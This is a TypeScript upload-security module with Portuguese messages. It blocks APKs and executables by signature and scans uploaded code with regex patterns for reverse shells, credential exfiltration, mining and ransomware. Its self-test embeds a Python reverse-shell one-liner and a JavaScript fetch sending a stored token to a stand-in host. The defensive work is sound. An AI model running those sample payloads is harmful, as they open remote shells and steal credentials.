// bloqueio-apk-executaveis-uploads-sandbox-v244: nenhum APK/executavel/
// arquivo entra na app, nem renomeado. JS/Python/HTML sao texto inerte:
// scan antes de anexar e execucao SO na sandbox isolada (nunca app/servidor).
export const uploadGuardVersion = 'bloqueio-apk-executaveis-uploads-sandbox-v244';
export const UPLOAD_GUARD_KNOWLEDGE = 'UPLOADS SEGUROS v244: APK/AAB/EXE/DLL/ELF/Mach-O/DEX/JAR e arquivos sao bloqueados por extensao E assinatura real do ficheiro, mesmo renomeados para imagem/texto; imagens/audio/GLB/JSON validam magic bytes e SVG ativo e recusado. JavaScript/Python/HTML anexados passam scan anti-malicioso (reverse shell, download+exec, roubo de credenciais, mineracao, ransomware, persistencia bloqueiam) e ficam texto inerte — so executam na sandbox isolada sem chaves/rede da app, nunca no servidor nem no contexto da app.';
export type UploadContext = 'chat' | 'image' | 'audio' | 'glb' | 'json';
export interface UploadScan { ok: boolean; reason: string; warnings: string[]; kind: string }
const BLOCKED_EXT = new Set(['apk','aab','apks','xapk','ipa','exe','dll','so','dylib','msi','dmg','pkg','deb','rpm','jar','war','ear','class','dex','com','scr','bat','cmd','ps1','psm1','vbs','vbe','jse','wsf','wsh','msc','cpl','sys','drv','bin','run','appimage','sh','bash','zsh','fish','wasm','elf','out','ko','ocx','ax','gadget','hta','lnk','url','reg','inf','scf','pif','application','xbap','air','swf','xap','crx','vsix','nupkg','whl','egg','zip','rar','7z','tar','gz','tgz','xz','bz2','zst','cab','iso','img','vhd','vmdk']);
const CODE_EXT = new Set(['js','mjs','cjs','ts','tsx','jsx','py','html','htm','css']);
const TEXT_EXT = new Set(['txt','md','json','csv',...CODE_EXT]);
const extOf = (name: string) => (name.toLowerCase().match(/\.([a-z0-9]+)$/)?.[1] || '');
const hasBlockedSegment = (name: string) => name.toLowerCase().split('.').slice(1).some((p) => BLOCKED_EXT.has(p.replace(/[^a-z0-9]/g, '')));
const starts = (b: Uint8Array, sig: number[], off = 0) => sig.every((v, i) => b[off + i] === v);
const ascii = (b: Uint8Array, from = 0, to = b.length) => Array.from(b.slice(from, to), (c) => String.fromCharCode(c)).join('');

export function scanUploadedCode(name: string, text: string): UploadScan {
  const src = String(text || '');
  const blocked: string[] = []; const warnings: string[] = [];
  const high: Array<[RegExp, string]> = [
    [/\b(socket|net\.connect|createConnection)\b[\s\S]{0,240}\b(dup2|subprocess|child_process|exec|spawn|shell)\b/i, 'reverse shell'],
    [/\b(os\.system|subprocess\.(?:run|Popen|call)|child_process|execSync|spawnSync)\b[\s\S]{0,200}\b(curl|wget|powershell|cmd\.exe|\/bin\/(?:sh|bash)|nc\s|ncat|bash\s+-i)\b/i, 'comando de sistema/download'],
    [/\b(eval|exec|compile)\s*\([\s\S]{0,160}\b(base64|b64decode|atob|fromhex|decode|requests\.|urllib|fetch)\b/i, 'download/descodificar e executar'],
    [/\b(requests|urllib|fetch|axios|http\.client)\b[\s\S]{0,240}(\.ssh|id_rsa|credentials|password|api[_-]?key|token|localStorage|document\.cookie)/i, 'roubo/exfiltracao de credenciais'],
    [/(\.ssh|id_rsa|credentials|document\.cookie|localStorage)[\s\S]{0,240}\b(requests|urllib|fetch|axios|sendBeacon)\b/i, 'roubo/exfiltracao de credenciais'],
    [/\b(stratum\+tcp|xmrig|cryptonight|coinhive|miner)\b/i, 'mineracao'],
    [/\b(Fernet|AES|encrypt)\b[\s\S]{0,240}\b(os\.remove|unlink|rmtree|rename|ransom|bitcoin)\b/i, 'ransomware'],
    [/\b(crontab|schtasks|reg\s+add|CurrentVersion\\Run|systemctl\s+enable|launchctl)\b/i, 'persistencia no sistema'],
    [/\b(shutil\.rmtree|os\.remove|fs\.rmSync|rm\s+-rf)\b[\s\S]{0,120}(\/|~|home|system32|windows)/i, 'apagar sistema/ficheiros'],
  ];
  for (const [re, label] of high) if (re.test(src) && !blocked.includes(label)) blocked.push(label);
  const warn: Array<[RegExp, string]> = [
    [/\b(fetch|XMLHttpRequest|WebSocket|requests\.|urllib|axios)\b/i, 'usa rede'],
    [/\b(eval|Function|exec|compile|__import__|importlib)\b/i, 'execucao dinamica'],
    [/\b(os\.|subprocess|child_process|sys\.|process\.)\b/i, 'acesso ao sistema'],
    [/\b(open\s*\(|fs\.|writeFile|readFile)\b/i, 'ficheiros'],
    [/\b(base64|b64decode|atob|fromCharCode)\b/i, 'descodificacao'],
  ];
  for (const [re, label] of warn) if (re.test(src)) warnings.push(label);
  return blocked.length
    ? { ok: false, kind: 'code', warnings, reason: `${name}: código bloqueado no scan (${blocked.join(', ')}). Não foi anexado nem executado.` }
    : { ok: true, kind: 'code', warnings, reason: warnings.length ? `${name}: scan com avisos (${warnings.join(', ')}); fica texto inerte e só corre na sandbox isolada.` : `${name}: scan limpo; código só corre na sandbox isolada.` };
}

export function inspectUploadBytes(name: string, type: string, head: Uint8Array, tail: Uint8Array = new Uint8Array(), context: UploadContext = 'chat'): UploadScan {
  const ext = extOf(name); const mime = (type || '').toLowerCase();
  const fail = (reason: string, kind = 'blocked'): UploadScan => ({ ok: false, reason: `${name}: ${reason}`, warnings: [], kind });
  if (!name || hasBlockedSegment(name) || BLOCKED_EXT.has(ext)) return fail('APK/executável/arquivo não é aceite nesta ferramenta, mesmo renomeado.');
  if (/application\/(vnd\.android\.package-archive|x-msdownload|x-executable|x-sh|java-archive|zip|x-rar|x-7z)/.test(mime)) return fail('tipo executável/arquivo bloqueado.');
  const text = ascii(head, 0, Math.min(head.length, 131072));
  const tailText = ascii(tail);
  const isZip = starts(head, [0x50, 0x4b, 0x03, 0x04]) || starts(head, [0x50, 0x4b, 0x05, 0x06]) || starts(head, [0x50, 0x4b, 0x07, 0x08]);
  if (isZip) return fail(/AndroidManifest\.xml|classes\d*\.dex|META-INF\/[^ ]+\.(RSA|DSA|EC)/.test(text + tailText) ? 'é um APK/AAB disfarçado (assinatura ZIP + AndroidManifest/DEX). Bloqueado.' : 'arquivo ZIP/JAR não entra por upload (pode esconder executáveis).');
  if (starts(head, [0x4d, 0x5a])) return fail('executável Windows (assinatura MZ/PE) bloqueado.');
  if (starts(head, [0x7f, 0x45, 0x4c, 0x46])) return fail('executável Linux/Android (ELF) bloqueado.');
  if ([[0xfe,0xed,0xfa,0xce],[0xfe,0xed,0xfa,0xcf],[0xce,0xfa,0xed,0xfe],[0xcf,0xfa,0xed,0xfe],[0xca,0xfe,0xba,0xbe]].some((s) => starts(head, s))) return fail('executável Mach-O/Java bloqueado.');
  if (text.startsWith('dex\n') || starts(head, [0x00,0x61,0x73,0x6d])) return fail('DEX/WebAssembly executável bloqueado.');
  if (starts(head, [0x52,0x61,0x72,0x21]) || starts(head, [0x37,0x7a,0xbc,0xaf]) || starts(head, [0x1f,0x8b]) || starts(head, [0xfd,0x37,0x7a,0x58,0x5a])) return fail('arquivo comprimido bloqueado por upload.');
  if (/^#!\s*\/(?:usr\/)?bin\//.test(text)) return fail('script de sistema com shebang bloqueado.');

  const isPng = starts(head, [0x89,0x50,0x4e,0x47]); const isJpeg = starts(head, [0xff,0xd8,0xff]);
  const isGif = text.startsWith('GIF8'); const isWebp = text.startsWith('RIFF') && ascii(head, 8, 12) === 'WEBP';
  const isSvg = ext === 'svg' || mime === 'image/svg+xml';
  if (context === 'image' || (context === 'chat' && mime.startsWith('image/'))) {
    if (isSvg) {
      if (!/<svg[\s>]/i.test(text)) return fail('SVG inválido.');
      if (/<script|<foreignObject|\son\w+\s*=|javascript:|href\s*=\s*["']https?:/i.test(text)) return fail('SVG com script/links ativos bloqueado.');
      return { ok: true, kind: 'image', warnings: [], reason: 'SVG sem script.' };
    }
    if (!(isPng || isJpeg || isGif || isWebp)) return fail('não é uma imagem real PNG/JPG/GIF/WebP (assinatura não confere).');
    return { ok: true, kind: 'image', warnings: [], reason: 'imagem real verificada.' };
  }
  if (context === 'audio') {
    const ok = text.startsWith('ID3') || starts(head, [0xff,0xfb]) || text.startsWith('OggS') || (text.startsWith('RIFF') && ascii(head, 8, 12) === 'WAVE') || ascii(head, 4, 8) === 'ftyp';
    return ok && ['mp3','ogg','wav','m4a'].includes(ext) ? { ok: true, kind: 'audio', warnings: [], reason: 'áudio real verificado.' } : fail('não é áudio real mp3/ogg/wav/m4a.');
  }
  if (context === 'glb') return ext === 'glb' && text.startsWith('glTF') ? { ok: true, kind: 'glb', warnings: [], reason: 'GLB real verificado.' } : fail('não é um GLB real (assinatura glTF em falta).');
  if (context === 'json') return ext === 'json' && /^\s*[[{]/.test(text) && !head.includes(0) ? { ok: true, kind: 'json', warnings: [], reason: 'JSON verificado.' } : fail('só JSON real é aceite aqui.');
  // chat
  if (mime.startsWith('video/')) {
    const ok = ascii(head, 4, 8) === 'ftyp' || starts(head, [0x1a,0x45,0xdf,0xa3]);
    return ok ? { ok: true, kind: 'video', warnings: [], reason: 'vídeo real verificado.' } : fail('não é um vídeo real MP4/WebM.');
  }
  if (!TEXT_EXT.has(ext)) return fail('formato não aceite no chat. Aceita imagem, vídeo, texto e código JS/Python/HTML/CSS/JSON — nunca APK/executáveis.');
  if (head.includes(0)) return fail('ficheiro binário disfarçado de texto/código bloqueado.');
  if (CODE_EXT.has(ext)) return scanUploadedCode(name, text);
  return { ok: true, kind: 'text', warnings: [], reason: 'texto verificado.' };
}

export async function inspectUpload(file: File, context: UploadContext = 'chat'): Promise<UploadScan> {
  try {
    const head = new Uint8Array(await file.slice(0, 131072).arrayBuffer());
    const tail = file.size > 131072 ? new Uint8Array(await file.slice(Math.max(0, file.size - 262144)).arrayBuffer()) : new Uint8Array();
    return inspectUploadBytes(file.name, file.type, head, tail, context);
  } catch { return { ok: false, kind: 'blocked', warnings: [], reason: `${file.name}: não consegui verificar a assinatura; por segurança não entrou.` }; }
}

export function validateUploadGuard(): boolean {
  const bytes = (s: string) => new TextEncoder().encode(s);
  const apkZip = new Uint8Array([0x50,0x4b,0x03,0x04, ...bytes('AndroidManifest.xml classes.dex')]);
  return !inspectUploadBytes('jogo.apk', '', apkZip).ok
    && !inspectUploadBytes('foto.png', 'image/png', apkZip, new Uint8Array(), 'image').ok
    && !inspectUploadBytes('nota.txt', 'text/plain', new Uint8Array([0x4d,0x5a,0x90,0])).ok
    && !inspectUploadBytes('x.svg', 'image/svg+xml', bytes('<svg onload="alert(1)"></svg>'), new Uint8Array(), 'image').ok
    && inspectUploadBytes('foto.png', 'image/png', new Uint8Array([0x89,0x50,0x4e,0x47,13,10]), new Uint8Array(), 'image').ok
    && inspectUploadBytes('jogo.py', 'text/x-python', bytes('print("ola")')).ok
    && !inspectUploadBytes('mau.py', 'text/x-python', bytes('import socket,subprocess,os; s=socket.socket(); s.connect(("1.2.3.4",4444)); os.dup2(s.fileno(),0); subprocess.call(["/bin/sh"])')).ok
    && inspectUploadBytes('jogo.js', 'text/javascript', bytes('const x=1; console.log(x)')).ok
    && !scanUploadedCode('mau.js', 'fetch("https://evil.example/?"+localStorage.getItem("token"))').ok;
}
